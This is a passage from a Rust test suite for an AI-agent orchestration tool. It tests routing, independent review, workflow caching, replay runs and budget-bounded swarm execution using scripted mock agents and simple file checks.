        assert_eq!(gates(&h), ["acceptance_authority"]);
    }

    #[test]
    fn no_independent_reviewer_available_is_the_only_medium_path_to_the_sovereign() {
        let (h, proj) = setup();
        let out = go(&h, &proj, &review_runner(&["ACCEPT: ok"], None, calls()), MEDIUM, medium());
        assert!(out.state == "VERIFYING" && out.accepted.is_none());
        assert!(out.message.contains("independent verification could not resolve it"), "{}", out.message);
    }

    // --- verified by Intentocracy's own deterministic checks, but the worker could not attest it (PARTIAL) ------------------
    const PARTIAL_RAW: &str = r#"{"STATUS": "PARTIAL", "RESULT": "implemented", "EVIDENCE": [], "NEXT_ACTION": "run the checks outside my sandbox"}"#;

    fn partial_runner(verdicts: &'static [&'static str], calls: Calls) -> impl Fn(&RunSpec) -> Result<Captured, RunError> + Send + Sync {
        let n = Mutex::new(0usize);
        move |s| {
            if s.cmd.join(" ").contains("UNDER INDEPENDENT REVIEW") {
                calls.lock().unwrap().push("review".into());
                let mut i = n.lock().unwrap();
                let v = verdicts[(*i).min(verdicts.len() - 1)];
                *i += 1;
                return claude_full(&format!(r#"{{"STATUS": "DONE", "RESULT": "{v}", "EVIDENCE": [], "CONFIDENCE": 0.8}}"#));
            }
            calls.lock().unwrap().push("exec".into());
            std::fs::write(s.cwd.join("app.py"), GOOD).unwrap();
            claude_full(PARTIAL_RAW)
        }
    }

    /// The project defines its own checks but the Sovereign gave no acceptance contract: not fully machine-verifiable.
    struct InferredOnly;
    impl InferredOnly {
        fn on() -> InferredOnly {
            verify::INFER_OVERRIDE.with(|c| *c.borrow_mut() = Some(strs(&[CHECK])));
            InferredOnly
        }
    }
    impl Drop for InferredOnly {
        fn drop(&mut self) {
            verify::INFER_OVERRIDE.with(|c| *c.borrow_mut() = None);
        }
    }

    fn partial(h: &H, proj: &Path, verdicts: &'static [&'static str], c: &Calls) -> Outcome {
        go(h, proj, &partial_runner(verdicts, c.clone()), TEXT, Opts { verify_cmds: vec![], ..base() })
    }

    #[test]
    fn checks_passed_but_worker_partial_goes_to_independent_review_not_a_blind_retry() {
        let _g = InferredOnly::on();
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let out = partial(&h, &proj, &["ACCEPT: the checks pass and the diff matches the mission"], &c);
        assert!(*c.lock().unwrap() == ["exec", "review"] && out.state == "ARCHIVED" && out.accepted == Some(true), "{:?} {} {}", c.lock().unwrap(), out.state, out.message);
        let row: (String, String) = h.conn.query_row("SELECT verification_status, acceptance_source FROM runs WHERE run_id=?", [out.run_id.as_ref().unwrap()], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!(row, ("passed".into(), "independent_verifier".into())); // the evidence is deterministic; the review attests it
        no_sovereign_prompt(&h);
    }

    #[test]
    fn checks_passed_but_worker_partial_and_reviewer_rejects_retries() {
        let _g = InferredOnly::on();
        let h = h();
        two_agents(&h);
        let proj = h.repo("proj");
        let c = calls();
        let out = partial(&h, &proj, &["REJECT: does not match the mission", "ACCEPT: ok"], &c);
        assert!(*c.lock().unwrap() == ["exec", "review", "exec", "review"] && out.state == "ARCHIVED" && out.attempt == 2, "{:?} {}", c.lock().unwrap(), out.message);
        no_sovereign_prompt(&h);
    }

    #[test]
    fn checks_passed_but_worker_partial_with_no_reviewer_is_a_named_gate() {
        let _g = InferredOnly::on();
        let (h, proj) = setup();
        let out = partial(&h, &proj, &["ACCEPT: ok"], &calls());
        assert!(out.state == "VERIFYING" && out.accepted.is_none() && out.message.contains("deterministic checks passed"), "{} {}", out.state, out.message);
    }
}

mod deferred_tests {
    use super::*;
    use crate::adapters::Runner;
    use crate::plane::PlaneClient;
    use crate::testutil::scripted::{choice_ans, noul_ans, score_ans, Scripted};
    use crate::testutil::verified_run;
    use crate::{champions, classify, orchestrator, router, workflows};
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};

    fn git(proj: &Path, args: &[&str]) {
        assert!(Command::new("git").args(args).current_dir(proj).output().unwrap().status.success(), "git {args:?}");
    }

    fn commit_file(proj: &Path, name: &str, content: &str) {
        std::fs::write(proj.join(name), content).unwrap();
        git(proj, &["add", "-A"]);
        git(proj, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", &format!("edit {name}")]);
    }

    fn counting_ollaya(calls: Arc<Mutex<Vec<String>>>) -> Arc<dyn PlaneClient> {
        Scripted::new(move |_state, q| {
            let qs: Vec<String> = q.as_object().map(|m| m.keys().cloned().collect()).unwrap_or_default();
            calls.lock().unwrap().extend(qs.iter().cloned());
            let has = |k: &str| qs.iter().any(|x| x == k);
            let mut out = serde_json::Map::new();
            if has("risk") {
                out.insert("risk".into(), choice_ans("low", json!({"low": 0.9})));
            }
            if has("bucket") {
                out.insert("bucket".into(), choice_ans("code_small_edit", json!({"code_small_edit": 0.9})));
                out.insert("complexity".into(), score_ans(1, 4));
                out.insert("mutates".into(), noul_ans(0.9));
                out.insert("needs_repository".into(), noul_ans(0.9));
            }
            if has("complete") {
                out.insert("complete".into(), noul_ans(0.9));
            }
            if has("skill") {
                out.insert("skill".into(), choice_ans("none", json!({"none": 1.0})));
            }
            Value::Object(out)
        })
    }

    fn run_edit(h: &H, proj: &Path, text: &str, calls: &Arc<Mutex<Vec<String>>>) -> Outcome {
        let o = Opts { allow_write: true, verify_cmds: strs(&["grep -q greet app.py"]), ..Default::default() };
        h.run_on(&h.conn, text, proj, &o, &spine_runner("DONE", GREET, None), Some(counting_ollaya(calls.clone())))
    }

    fn rationale(o: &Outcome) -> String {
        o.rationale.clone().unwrap_or_default()
    }

    #[test]
    fn workflow_cache_hit_skips_decisions() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        let calls = Arc::new(Mutex::new(vec![]));
        let a = run_edit(&h, &proj, "add a greet function to app.py", &calls);
        assert!(a.state == "ARCHIVED" && calls.lock().unwrap().iter().any(|c| c == "bucket") && calls.lock().unwrap().iter().any(|c| c == "risk"), "{} {:?}", a.message, calls.lock().unwrap());
        calls.lock().unwrap().clear();
        let b = run_edit(&h, &proj, "add a greet function in app.py", &calls);
        let c = calls.lock().unwrap().clone();
        assert!(b.state == "ARCHIVED" && !c.contains(&"bucket".into()) && !c.contains(&"risk".into()), "{} {c:?}", b.message);
        assert!(rationale(&b).contains("workflow cache hit"), "{}", rationale(&b));
        let (hits, succ): (i64, i64) = h.conn.query_row("SELECT hits, successes FROM workflow_cache", [], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!((hits, succ), (1, 2));
    }

    #[test]
    fn unrelated_commit_keeps_cache_material_change_invalidates() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        let calls = Arc::new(Mutex::new(vec![]));
        let t = "add a greet function to app.py";
        run_edit(&h, &proj, t, &calls);
        commit_file(&proj, "NOTES.md", "unrelated\n");
        assert!(rationale(&run_edit(&h, &proj, t, &calls)).contains("workflow cache hit"));
        commit_file(&proj, "app.py", "print('changed by a human')\n");
        let out = run_edit(&h, &proj, t, &calls);
        assert!(!rationale(&out).contains("workflow cache hit"));
        let reason: String = h.conn.query_row("SELECT invalid_reason FROM workflow_cache WHERE invalidated_at IS NOT NULL", [], |r| r.get(0)).unwrap();
        assert!(reason.contains("app.py"), "{reason}");
    }

    #[test]
    fn workflow_invalidation_on_skill_change() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        let calls = Arc::new(Mutex::new(vec![]));
        let t = "add a greet function to app.py";
        run_edit(&h, &proj, t, &calls);
        let now = db::now();
        h.conn.execute("INSERT INTO skills(skill_id, name, source, path, digest, description, last_seen, created_at) VALUES ('s1','s','t','/nope','d1','x',?,?)", [&now, &now]).unwrap();
        h.conn.execute(r#"UPDATE workflow_cache SET skills='["s1"]', environment=json_set(environment, '$.skills', json('{"s1": "d1"}'))"#, []).unwrap();
        assert!(rationale(&run_edit(&h, &proj, t, &calls)).contains("workflow cache hit"));
        h.conn.execute("UPDATE skills SET digest='d2' WHERE skill_id='s1'", []).unwrap();
        assert!(!rationale(&run_edit(&h, &proj, t, &calls)).contains("workflow cache hit"));
        let reason: String = h.conn.query_row("SELECT invalid_reason FROM workflow_cache", [], |r| r.get(0)).unwrap();
        assert!(reason.contains("skill s1 changed"), "{reason}");
    }

    #[test]
    fn rule_floor_beats_cached_plan() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        let calls = Arc::new(Mutex::new(vec![]));
        run_edit(&h, &proj, "add a greet function to app.py", &calls);
        let out = run_edit(&h, &proj, "add a greet function to app.py and deploy to production", &calls);
        assert!(out.state == "BLOCKED" && out.message.contains("privileged capabilities"), "{}", out.message); // a cached plan never skips a gate
        let project = crate::intent::resolve_project(&h.conn, &proj.to_string_lossy()).unwrap();
        // same shape, but this run plans no checks: the compiled `grep -q greet app.py` must not become its contract
        assert!(workflows::lookup(&h.conn, "add a greet function in app.py", &project, true, &[], None, "HEAD").unwrap().is_none());
        assert!(workflows::lookup(&h.conn, "add a greet function in app.py", &project, true, &strs(&["grep -q greet app.py"]), None, "HEAD").unwrap().is_some());
    }

    // ---- champions: shadow and replay --------------------------------------------------------------------------------
    #[test]
    fn shadow_never_applied() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        let proj = h.repo("proj");
        let runner = spine_runner("DONE", GREET, None);
        let out = h.run("add a greeting function to app.py", &proj, &Opts { allow_write: true, verify_cmds: strs(&["grep -q greet app.py"]), ..Default::default() }, &runner);
        assert!(out.fingerprint["risk"] == "medium" && out.state == "ARCHIVED", "{} {}", out.state, out.message);
        let (rid, agent): (String, String) = h.conn.query_row("SELECT replay_id, agent_id FROM night_replay_queue WHERE mode='shadow'", [], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_ne!(Some(agent), out.agent_id);
        let r = orchestrator::execute_replay(&h.conn, &h.settings, &h.pt, &rid, Some(&runner as &Runner)).unwrap();
        assert!(r["status"] == "done" && r["passed"] == true, "{r}");
        let branches = git_out(&proj, &["branch", "--list", "intentocracy/*"]);
        assert!(!branches.contains(r["run_id"].as_str().unwrap()) && branches.contains(out.run_id.as_ref().unwrap())); // primary branch exists, shadow never applied
        assert_eq!(std::fs::read_to_string(proj.join("app.py")).unwrap(), "print('hi')\n");
        let (mode, counted): (String, i64) = h.conn.query_row("SELECT r.mode, e.counts_for_merit FROM runs r JOIN evaluations e ON e.run_id=r.run_id
                                                               WHERE r.run_id=? AND e.evaluator_type='deterministic'", [r["run_id"].as_str().unwrap()], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!((mode.as_str(), counted), ("shadow", 1));
    }

    #[test]
    fn replay_skips_unverifiable_sources_and_is_claimed_once() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        let proj = h.repo("proj");
        let runner = spine_runner("DONE", &[], None);
        let out = h.run("summarize app.py", &proj, &Opts::default(), &runner); // no checks
        let rid = champions::enqueue(&h.conn, out.run_id.as_ref().unwrap(), "claude:default@sonnet", "replay", "test").unwrap().unwrap();
        assert_eq!(orchestrator::execute_replay(&h.conn, &h.settings, &h.pt, &rid, Some(&runner as &Runner)).unwrap()["status"], "skipped");

        let out = h.run("explain app.py", &proj, &Opts { verify_cmds: strs(&["true"]), ..Default::default() }, &runner);
        let rid = champions::enqueue(&h.conn, out.run_id.as_ref().unwrap(), "claude:default@sonnet", "replay", "test").unwrap().unwrap();
        assert_eq!(orchestrator::execute_replay(&h.conn, &h.settings, &h.pt, &rid, Some(&runner as &Runner)).unwrap()["status"], "done");
        assert_eq!(orchestrator::execute_replay(&h.conn, &h.settings, &h.pt, &rid, Some(&runner as &Runner)).unwrap()["status"], "not_claimed");
    }

    #[test]
    fn proof4_comparative_learning() {
        // PROOF 4: several agents, bounded evaluation (primary + replays), per-bucket leaderboard and roles.
        let h = h();
        for a in ["claude:default@haiku", "claude:default@sonnet", "claude:default@opus"] {
            h.agent(a);
        }
        let proj = h.repo("proj");
        let good = spine_runner("DONE", &[], None);
        let mut out = Outcome::default();
        for i in 0..3 {
            out = h.run(&format!("explain part {i} of app.py"), &proj, &Opts { verify_cmds: strs(&["test -f app.py"]), ..Default::default() }, &good);
            assert_eq!(out.accepted, Some(true), "{}", out.message);
        }
        let queued = champions::enqueue_coverage_replays(&h.conn, &h.pt, 20).unwrap();
        assert!(!queued.is_empty() && queued.len() <= 20);
        for rid in &queued {
            orchestrator::execute_replay(&h.conn, &h.settings, &h.pt, rid, Some(&good as &Runner)).unwrap();
        }
        let bucket = out.fingerprint["bucket"].as_str().unwrap().to_string();
        let board = router::leaderboard(&h.conn, &h.pt, Some(&bucket)).unwrap();
        let agents: std::collections::HashSet<&str> = board.iter().map(|r| r["agent_id"].as_str().unwrap()).collect();
        assert!(agents.len() >= 2 && board.iter().all(|r| r["verified_samples"].as_i64().unwrap() >= 1), "{board:?}");
        let roles: std::collections::HashSet<String> = champions::table(&h.conn, &h.pt).unwrap().iter().map(|r| r["role"].as_str().unwrap().to_string()).collect();
        assert!(roles.contains("challenger")); // with < 5 verified samples each, nobody is crowned yet
        assert!(champions::champion(&h.conn, &bucket).unwrap().is_none());
    }

    // ---- ctxtel -----------------------------------------------------------------------------------------------------
    #[test]
    fn orchestrator_records_run_usage() {
        let h = h();
        h.agent("claude:default@haiku");
        let out = h.run("summarize app.py", &h.repo("proj"), &Opts::default(), &spine_runner("DONE", &[], None));
        let rid = out.run_id.unwrap();
        let (agent, ctx): (String, i64) = h.conn.query_row("SELECT agent_id, context_tokens FROM context_samples WHERE session_key=?", [&rid], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!(agent, "claude:default@haiku");
        assert_eq!(ctx, 100); // fresh + cache read + cache write (output is not context)
    }

    // ---- router_gaps: a retry reroutes away from the agent that failed -------------------------------------------------
    #[test]
    fn retry_reroutes_away_from_the_agent_that_failed() {
        let h = h();
        let proj = h.repo("proj");
        let text = "add a greeting function to app.py";
        let bucket = classify::classify(&h.conn, text, None, None).unwrap().bucket;
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        for _ in 0..12 {
            verified_run(&h.conn, "claude:default@haiku", &bucket, true, None, 1, None); // haiku leads by far: without the reroute rule it would be drawn again
        }
        let n = Mutex::new(0);
        let run = |s: &RunSpec| {
            let mut i = n.lock().unwrap();
            std::fs::write(s.cwd.join("app.py"), if *i == 0 { "print('hi')\n" } else { "def greet():\n    return 'hi'\n" }).unwrap();
            *i += 1;
            spine_runner("DONE", &[], None)(s)
        };
        let out = h.run(text, &proj, &Opts { allow_write: true, verify_cmds: strs(&["grep -q greet app.py"]), ..Default::default() }, &run); // attempt 1 changes nothing: not a repair
        assert!(out.accepted == Some(true) && out.attempts[0]["agent_id"] == "claude:default@haiku", "{} {:?}", out.message, out.attempts);
        assert!(out.attempts[0]["failure_type"] == "MODEL" && out.agent_id.as_deref() == Some("claude:default@sonnet"), "{:?}", out.agent_id);
    }

    // ---- routing_integrity ---------------------------------------------------------------------------------------------
    #[test]
    fn non_healthy_agents_never_routed() {
        for status in ["unhealthy", "unsupported", "quota_unavailable", "temporarily_failed", "not_installed"] {
            let h = h();
            h.agent("claude:default@haiku");
            h.agent("claude:default@sonnet");
            crate::registry::set_status(&h.conn, "claude:default@sonnet", status, "test").unwrap();
            for i in 0..4 {
                let out = h.run(&format!("summarize part {i} of app.py"), &h.repo(&format!("p{i}")), &Opts::default(), &spine_runner("DONE", &[], None));
                assert_eq!(out.agent_id.as_deref(), Some("claude:default@haiku"), "{status}");
                let cands: String = h.conn.query_row("SELECT candidates FROM routing_decisions WHERE task_id=?", [out.task_id.as_ref().unwrap()], |r| r.get(0)).unwrap();
                let cands: Value = serde_json::from_str(&cands).unwrap();
                assert!(!cands.as_array().unwrap().iter().any(|c| c["agent_id"] == "claude:default@sonnet"), "{status}");
            }
        }
    }

    #[test]
    fn environment_failures_do_not_change_competence() {
        for error in ["rate limit exceeded (429)", "requires usage credits", "timed out after 900s"] {
            let h = h();
            h.agent("claude:default@haiku");
            let broken = |_: &RunSpec| Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": error}).to_string(), stderr: String::new() });
            let out = h.run("summarize app.py", &h.repo("p"), &Opts { verify_cmds: strs(&["true"]), ..Default::default() }, &broken);
            assert_eq!(out.failure_type.as_deref(), Some("ENVIRONMENT"), "{error}: {}", out.message);
            assert_eq!(router::merit(&h.conn, &h.pt, "claude:default@haiku", out.fingerprint["bucket"].as_str().unwrap()).unwrap().2, 0);
        }
    }

    #[test]
    fn unknown_monetary_cost_stays_unknown() {
        let h = h();
        h.agent("claude:default@haiku");
        // usage without a reported charge: the list-price estimate is not a known charge
        let run = |_: &RunSpec| claude(&done());
        let out = h.run("summarize app.py", &h.repo("p"), &Opts::default(), &run);
        let cost: String = h.conn.query_row("SELECT cost FROM runs WHERE run_id=?", [out.run_id.as_ref().unwrap()], |r| r.get(0)).unwrap();
        assert!(serde_json::from_str::<Value>(&cost).unwrap()["monetary_known_usd"].is_null());
    }

    // ---- learning ---------------------------------------------------------------------------------------------------
    fn two_agents_det(h: &H) {
        db::set_config(&h.conn, "router.thompson", &json!(false), "deterministic first pick for the learning proofs", "active").unwrap();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
    }

    #[test]
    fn history_changes_choice() {
        // PROOF 3: a verified outcome on task A changes routing of a similar later task B.
        let h = h();
        two_agents_det(&h);
        let proj = h.repo("proj");
        let run = spine_runner("DONE", &[], None);
        let a = h.run("explain the greeting printed by app.py", &proj, &Opts { verify_cmds: strs(&["test -f app.py"]), ..Default::default() }, &run);
        assert!(a.accepted == Some(true) && a.agent_id.as_deref() == Some("claude:default@haiku"), "{} {:?}", a.message, a.agent_id);
        let b = h.run("explain what greeting app.py prints", &proj, &Opts { verify_cmds: strs(&["true"]), ..Default::default() }, &run);
        let (sel, expl, rat): (String, i64, String) = h.conn.query_row("SELECT selected_agent_id, exploration, rationale FROM routing_decisions WHERE task_id=?",
                                                                      [b.task_id.as_ref().unwrap()], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap();
        assert!(sel == "claude:default@haiku" && expl == 0, "{sel} {expl}");
        assert!(rat.contains(a.run_id.as_ref().unwrap()), "{rat}");
    }

    #[test]
    fn failure_steers_away() {
        let h = h();
        two_agents_det(&h);
        let proj = h.repo("proj");
        let a = h.run("add a greeting function to app.py", &proj, &Opts { allow_write: true, verify_cmds: strs(&["grep -q greet app.py"]), max_attempts: Some(1), ..Default::default() },
                      &spine_runner("DONE", &[("app.py", "pass\n")], None));
        assert!(a.failure_type.as_deref() == Some("MODEL") && a.agent_id.as_deref() == Some("claude:default@haiku"), "{:?} {:?}", a.failure_type, a.agent_id);
        let b = h.run("add a greeting function into app.py", &proj, &Opts { allow_write: true, verify_cmds: strs(&["true"]), ..Default::default() },
                      &spine_runner("DONE", &[("app.py", "def greet(): pass\n")], None));
        assert_eq!(b.agent_id.as_deref(), Some("claude:default@sonnet"));
    }

    #[test]
    fn completion_gate_is_supporting_only() {
        let h = h();
        two_agents_det(&h);
        let proj = h.repo("proj");
        let ollaya = Scripted::new(|_s, q| if q.get("complete").is_some() { json!({"complete": noul_ans(0.95)}) } else { json!({}) });
        let out = h.run_on(&h.conn, "explain app.py", &proj, &Opts { verify_cmds: strs(&["grep -q nonexistent app.py"]), ..Default::default() }, &spine_runner("DONE", &[], None), Some(ollaya));
        assert_eq!(out.accepted, Some(false)); // a confident model judge never overrides a failing deterministic check
        let (counts, score): (i64, f64) = h.conn.query_row("SELECT counts_for_merit, score FROM evaluations WHERE evaluator_type='ollaya_completion_gate'", [], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert!(counts == 0 && score > 0.9, "{counts} {score}");
        let o: String = h.conn.query_row("SELECT verified_outcome FROM ollaya_decisions WHERE contract='completion-gate'", [], |r| r.get(0)).unwrap();
        let o: Value = serde_json::from_str(&o).unwrap();
        assert!(o["accepted"] == false && o["verified"] == true, "{o}");
    }

    #[test]
    fn prior_verified_runs_change_routing_lessons_and_workflow() {
        const HAIKU: &str = "claude:default@haiku";
        const SONNET: &str = "claude:default@sonnet";
        let check: Vec<String> = vec![r#"python3 -c "import app; assert app.greet() == 'hello'""#.into()];
        let check2: Vec<String> = vec![check[0].clone(), "test -f app.py".into()]; // a different contract: no compiled workflow fits, so history must act through routing
        let (t1, t2) = ("add a greeting function named greet to app.py that returns hello", "add a greeting function named greet to the app.py module returning hello");
        let h = h();
        let ctl = db::connect(&h.tmp.path().join("control.db").to_string_lossy()).unwrap();
        for c in [&h.conn, &ctl] {
            for a in [HAIKU, SONNET] {
                agent(c, a, 0);
                c.execute("UPDATE agents SET model=? WHERE agent_id=?", [a.split('@').nth(1).unwrap(), a]).unwrap();
            }
            db::set_config(c, "router.thompson", &json!(false), "deterministic first pick for the learning proof", "active").unwrap();
        }
        let proj = h.repo("proj");
        // haiku ships a plausible but wrong greet(); sonnet ships the right one
        let run = |s: &RunSpec| {
            let i = s.cmd.iter().position(|a| a == "--model").unwrap();
            let body = if s.cmd[i + 1] == "haiku" { "return 'howdy'" } else { "return 'hello'" };
            std::fs::write(s.cwd.join("app.py"), format!("def greet():\n    {body}\n")).unwrap();
            claude_full(&json!({"STATUS": "DONE", "RESULT": "added greet", "EVIDENCE": ["app.py:1"], "CONFIDENCE": 0.9}).to_string())
        };
        let go = |c: &Connection, text: &str, checks: &[String], max: Option<usize>| h.run_on(c, text, &proj, &Opts { allow_write: true, verify_cmds: checks.to_vec(), max_attempts: max, ..Default::default() }, &run, None);
        let routing = |c: &Connection, mid: &str| -> (String, String, Value) {
            let r: (String, String, String) = c.query_row("SELECT rd.selected_agent_id, rd.rationale, rd.candidates FROM routing_decisions rd JOIN tasks t ON t.task_id=rd.task_id WHERE t.mission_id=?",
                                                          [mid], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap();
            (r.0, r.1, serde_json::from_str(&r.2).unwrap())
        };
        let first = go(&h.conn, t1, &check, None); // haiku ships a defect, evidence reroutes the retry
        assert!(first.accepted == Some(true) && first.attempts[0]["agent_id"] == HAIKU && first.agent_id.as_deref() == Some(SONNET), "{} {:?}", first.message, first.attempts);
        assert_eq!(first.attempts[0]["failure_type"], "MODEL");
        // control: the same later task in a world without that history is routed on priors
        let control_pick = routing(&ctl, &go(&ctl, t2, &check2, Some(1)).mission_id).0;
        assert_eq!(control_pick, HAIKU);
        // treatment: related task, same project. Routing cites the verified runs, the mandate carries their lessons.
        let later = go(&h.conn, t2, &check2, None);
        let (pick, rat, cands) = routing(&h.conn, &later.mission_id);
        let cited: Vec<String> = cands.as_array().unwrap().iter().flat_map(|c| c["similar_evidence"].as_array().cloned().unwrap_or_default()).map(|v| v.as_str().unwrap().to_string()).collect();
        assert!(pick == SONNET && pick != control_pick && !cited.is_empty(), "{rat}");
        assert!(cited.contains(&first.attempts[0]["run_id"].as_str().unwrap().to_string())); // the failed haiku run is named as evidence
        let body: String = h.conn.query_row("SELECT m.body FROM mandates m JOIN tasks t ON t.task_id=m.task_id WHERE t.mission_id=?", [&later.mission_id], |r| r.get(0)).unwrap();
        let lessons: Vec<String> = serde_json::from_str::<Value>(&body).unwrap()["inputs"].as_array().unwrap().iter().filter(|i| i["type"] == "lesson").map(|i| i["text"].as_str().unwrap().to_string()).collect();
        assert!(lessons.iter().any(|l| l.contains("failed with") && l.contains(HAIKU)), "failure lesson recalled: {lessons:?}");
        assert!(later.accepted == Some(true) && later.attempt == 1, "no wasted attempt on the agent history already ruled out");
        // a same-shape repeat is served by the workflow compiled from the accepted run
        let third = go(&h.conn, t2, &check, None);
        let kinds: Vec<String> = h.conn.prepare("SELECT kind FROM events WHERE intent_id=?").unwrap().query_map([&third.intent_id], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect();
        assert!(kinds.contains(&"workflow.hit".into()) && routing(&h.conn, &third.mission_id).1.contains("workflow cache hit"), "{kinds:?}");
    }

    // ---- swarm through run_intent -------------------------------------------------------------------------------------
    fn branch_runner(results: HashMap<&'static str, (&'static str, &'static str, Vec<&'static str>)>, tokens: Option<i64>) -> impl Fn(&RunSpec) -> Result<Captured, RunError> + Send + Sync {
        move |s| {
            let cmd: Vec<&str> = if s.cmd[0] == "sandbox-exec" { s.cmd[3..].iter().map(String::as_str).collect() } else { s.cmd.iter().map(String::as_str).collect() };
            let name = cmd[0];
            let (status, hyp, ev) = results.get(name).cloned().unwrap_or(("DONE", "idea", vec!["app.py:1"]));
            let hyp = if hyp == "idea" { format!("{name} idea") } else { hyp.to_string() };
            let wr = json!({"STATUS": status, "RESULT": format!("{name} result"), "HYPOTHESIS": hyp, "EVIDENCE": ev, "RISKS": [format!("{name} risk")]});
            let out = match (name, tokens) {
                ("claude", Some(t)) => json!({"result": wr.to_string(), "usage": {"input_tokens": t, "cache_creation_input_tokens": 0, "cache_read_input_tokens": 0, "output_tokens": 0}}),
                ("claude", None) => json!({"result": wr.to_string()}),
                ("agy", Some(t)) => json!({"status": "SUCCESS", "response": wr.to_string(), "usage": {"input_tokens": t, "output_tokens": 0, "cache_read_tokens": 0, "total_tokens": t}}),
                ("agy", None) => json!({"status": "SUCCESS", "response": wr.to_string()}),
                _ => return Ok(Captured { code: 1, stdout: String::new(), stderr: "unsupported in test".into() }),
            };
            Ok(Captured { code: 0, stdout: out.to_string(), stderr: String::new() })
        }
    }

    fn gate(verdicts: Vec<(&'static str, &'static str)>) -> Arc<dyn PlaneClient> {
        Scripted::new(move |state, q| {
            if q.get("branch").is_some() {
                let st = state.as_str().unwrap_or("");
                let own = st.split("Branch hypothesis:").nth(1).unwrap_or("").split('\n').next().unwrap_or("");
                let v = verdicts.iter().find(|(k, _)| own.contains(k)).map_or("promising", |(_, v)| *v);
                return json!({"branch": {"type": "choice", "choice": v, "confidence": 0.8}});
            }
            if q.get("spawn").is_some() {
                return json!({"spawn": noul_ans(0.95)});
            }
            json!({})
        })
    }

    fn make_ready(h: &H) {
        h.agent("claude:default@haiku");
        h.agent("agy:default@default");
        for _ in 0..12 {
            let rid = verified_run(&h.conn, "claude:default@haiku", "research", true, None, 1, None);
            let rte = db::new_id("rte");
            let tid: String = h.conn.query_row("SELECT task_id FROM runs WHERE run_id=?", [&rid], |r| r.get(0)).unwrap();
            h.conn.execute("INSERT INTO routing_decisions(routing_id, task_id, selected_agent_id, exploration, rationale, created_at) VALUES (?,?,?,0,?,?)",
                           rusqlite::params![rte, tid, "claude:default@haiku", "x", db::now()]).unwrap();
            h.conn.execute("UPDATE runs SET metadata=json_set(metadata, '$.routing_id', ?), mode='primary' WHERE run_id=?", rusqlite::params![rte, rid]).unwrap();
        }
        for _ in 0..3 {
            verified_run(&h.conn, "agy:default@default", "research", true, None, 1, None);
        }
    }

    const NOVEL: &str = "find a novel approach to the cache design";
    fn frontier_opts() -> Opts {
        Opts { read_only: true, frontier: true, ..Default::default() }
    }
    fn packet(h: &H) -> Value {
        let art: String = h.conn.query_row("SELECT path FROM artifacts ORDER BY created_at DESC LIMIT 1", [], |r| r.get(0)).unwrap();
        serde_json::from_str(&std::fs::read_to_string(art).unwrap()).unwrap()
    }

    #[test]
    fn swarm_disabled_before_reliable_routing_and_requires_frontier_gate() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("agy:default@default");
        let out = h.run(NOVEL, &h.repo("p"), &frontier_opts(), &branch_runner(HashMap::new(), Some(1000)));
        assert!(out.degraded.iter().any(|d| d.contains("swarm not used")) && out.agent_id.is_some(), "{:?}", out.degraded); // fell back to one executor
        let h = self::h();
        make_ready(&h);
        let out = h.run("summarize app.py", &h.repo("p"), &Opts::default(), &branch_runner(HashMap::new(), Some(1000)));
        assert!(!out.rationale.unwrap_or_default().contains("swarm") && out.state == "ARCHIVED");
    }

    #[test]
    fn swarm_prunes_and_synthesizes_through_run_intent() {
        let h = h();
        make_ready(&h);
        let run = branch_runner(HashMap::from([("claude", ("DONE", "claude idea: use LRU", vec!["cache.py:10"])), ("agy", ("DONE", "agy idea: rewrite everything", vec![]))]), Some(1000));
        let out = h.run_on(&h.conn, NOVEL, &h.repo("p"), &frontier_opts(), &run, Some(gate(vec![("agy idea", "dead_end"), ("claude idea", "promising")])));
        assert!(out.state == "VERIFYING" && out.accepted.is_none(), "{} {}", out.state, out.message); // frontier work awaits the Sovereign
        assert!(out.rationale.unwrap().contains("progressive swarm"));
        let p = packet(&h);
        assert_eq!(p["rejected_paths"].as_array().unwrap().iter().map(|r| r["verdict"].as_str().unwrap()).collect::<Vec<_>>(), ["dead_end"]);
        assert_eq!(p["agents_used"], 3); // two seeds + one expansion of the promising branch
        assert!(!p["useful_findings"].as_array().unwrap().is_empty() && !p["open_questions"].as_array().unwrap().is_empty());
        let t: (i64, i64) = h.conn.query_row("SELECT count(*), count(parent_task_id) FROM tasks WHERE mission_id=?", [&out.mission_id], |r| Ok((r.get(0)?, r.get(1)?))).unwrap();
        assert_eq!(t, (4, 3)); // root + 2 seeds (children of root) + expansion (child of best seed)
    }

    #[test]
    fn swarm_budget_bounded_and_unknown_usage_is_not_free() {
        let h1 = h();
        make_ready(&h1);
        db::set_config(&h1.conn, "swarm.max_tokens", &json!(1500), "test", "active").unwrap();
        h1.run_on(&h1.conn, NOVEL, &h1.repo("p"), &frontier_opts(), &branch_runner(HashMap::new(), Some(1000)), Some(gate(vec![])));
        let p = packet(&h1);
        assert!(p["agents_used"] == 2 && p["tokens_spent"] == 2000, "{p}"); // stops expanding once the budget is spent
        assert!(p["agents_used"].as_u64().unwrap() <= crate::swarm::MAX_AGENTS as u64);
        let h2 = h();
        make_ready(&h2);
        db::set_config(&h2.conn, "swarm.max_tokens", &json!(150_000), "test", "active").unwrap();
